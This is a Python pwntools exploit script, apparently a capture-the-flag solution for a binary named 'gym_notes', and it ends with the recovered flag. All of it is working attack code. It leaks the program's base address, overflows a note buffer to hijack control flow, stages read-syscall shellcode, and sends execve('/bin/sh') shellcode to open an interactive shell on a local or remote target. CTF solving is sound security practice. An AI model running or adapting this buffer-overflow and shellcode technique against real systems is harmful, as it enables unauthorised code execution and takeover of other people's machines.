from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./gym_notes_patched"
exe = ELF(_path)
libc = ELF("./libc.so.6", checksec=False)
_arch = 64
context.binary = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data):
    if(_arch == 64):
        return p64(_data, endian = 'little')
    return p32(_data, endian = 'little')

def _log(_str, _data):
    print(f"{_str}: {hex(_data)}")

chall = conn()

SHOW = 1
ADD = 2
DEL = 3
EDIT = 4

def _op(_rgx, _data):
    chall.sendafter(_rgx, _data)

def _show(_idx):
    _op(b'> ', str(SHOW).encode() + b'\n')
    _op(b'> ', str(_idx).encode())

def _add(_data):
    _op(b'> ', str(ADD).encode() + b'\n')
    _op(b'> ', _data)

def _delete():
    _op(b'> ', str(DEL).encode() + b'\n')

def _edit(_idx, _data):
    _op(b'> ', str(EDIT).encode() + b'\n')
    _op(b'> ', str(_idx).encode() + b'\n')
    _op(b'> ', _data)

def check():
    chall.interactive()
    exit()

def main():
    _delete()
    chall.recvuntil(b'Function ')
    exe.address = int(chall.recv(14), 16) - 0x16a6
    payload = b'a' * 0x978 + b'a' * 16 + p(exe.sym['addNote'])
    payload += b'\x00' * (0x10000 - len(payload))
    _add(payload + b'\n')

    payload = b'a' * 0x978 + b'a' * 9 + p(exe.sym['allowFunctionsExec'])
    payload += b'\x00' * (0x10000 - len(payload))
    _edit(0, payload + b'\n')
    payload = b'a' * 0x978 + b'a' * 8 + p(exe.sym['allowFunctionsExec'])
    payload += b'\x00' * (0x10000 - len(payload))
    _edit(0, payload + b'\n')

    _op(b'> ', b'2\n')
    chall.recvuntil(b'mprotect at ')
    _code = int(chall.recv(14), 16)
    _log("Shellcode: ", _code)
    _shellcode = asm(f'''
                    haha:
                    syscall
                    xor rdi, rdi
                    mov rsi, rdx
                    xor rdx, rdx
                    add dl, 0xff
                    jmp haha
                    ''')

    payload = b'a' * 0x970 + b'/bin/sh;' + _shellcode
    payload += b'a' * (8 - (len(payload) % 8)) + p(_code + 2)
    payload += b'\x00' * (0x10000 - len(payload))
    _edit(0, payload + b'\n')
    _op(b'> ', b'4\n')
    payload = asm(shellcraft.execve("/bin/sh", 0, 0))
    chall.sendline(payload)
    #b *main + 515
    check()

if __name__ == "__main__":
    main()

#Flag: flag{D1d_y0u_G3T_y0Ur_d00R_b4Ck?}
